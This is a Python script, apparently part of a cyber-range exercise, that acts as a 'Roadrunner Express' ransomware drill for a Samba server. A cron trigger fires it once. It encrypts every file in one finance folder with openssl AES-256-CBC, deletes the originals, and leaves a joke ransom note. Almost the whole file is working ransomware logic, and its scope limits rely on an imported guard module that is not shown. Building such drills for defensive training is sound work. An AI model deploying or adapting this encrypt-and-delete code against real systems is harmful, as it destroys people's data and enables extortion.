#!/usr/bin/env python3
"""Roadrunner Express: the scoped ransomware drill encryptor (samba box).

Encrypts every file inside ONE generated folder
(/srv/samba/shared_folder/Finance/2025/) with AES-256-CBC (openssl, pbkdf2),
replaces each with <name>.rre, drops a ransom note, and touches nothing else.
The share root, the scored flag.txt and every other share stay untouched.
The key is read from /etc/range-implants/rre.key and LEFT in place with
restrictive permissions (it is a Hard finding; Gold decrypts with it).

Fired once by /usr/local/lib/rre/trigger.sh (cron, stamp-gated).
"""

import os
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)          # apply.sh copies guard.py next to this file
import guard

FOLDER = "/srv/samba/shared_folder/Finance/2025"
KEY = "/etc/range-implants/rre.key"
NOTE = os.path.join(FOLDER, "ROADRUNNER-README.txt")
NOTE_TEXT = """ROADRUNNER EXPRESS
These finance files are encrypted. To get them back: pay in birdseed.
Send 500 kg to the ACMEE loading dock and read the note attached to the
anvil. No second chances. - Roadrunner Express
"""


def encrypt():
    guard.check(path=[FOLDER], root=FOLDER, stop_flag=guard.STOP_FLAG)
    enc = 0
    for name in sorted(os.listdir(FOLDER)):
        src = os.path.join(FOLDER, name)
        if not os.path.isfile(src) or name.endswith(".rre") or src == NOTE:
            continue
        dst = src + ".rre"
        st = os.stat(src)
        rc = subprocess.run(["openssl", "enc", "-aes-256-cbc", "-pbkdf2",
                             "-pass", "file:" + KEY, "-in", src, "-out", dst],
                            capture_output=True).returncode
        if rc != 0 or os.path.getsize(dst) == 0:
            continue
        os.chown(dst, st.st_uid, st.st_gid)
        os.chmod(dst, st.st_mode)
        os.remove(src)
        enc += 1
    if not os.path.exists(NOTE):
        with open(NOTE, "w") as fh:
            fh.write(NOTE_TEXT)
        st = os.stat(FOLDER)
        os.chown(NOTE, st.st_uid, st.st_gid)
    return enc


if __name__ == "__main__":
    n = encrypt()
    sys.stderr.write("roadrunner: encrypted %d files\n" % n)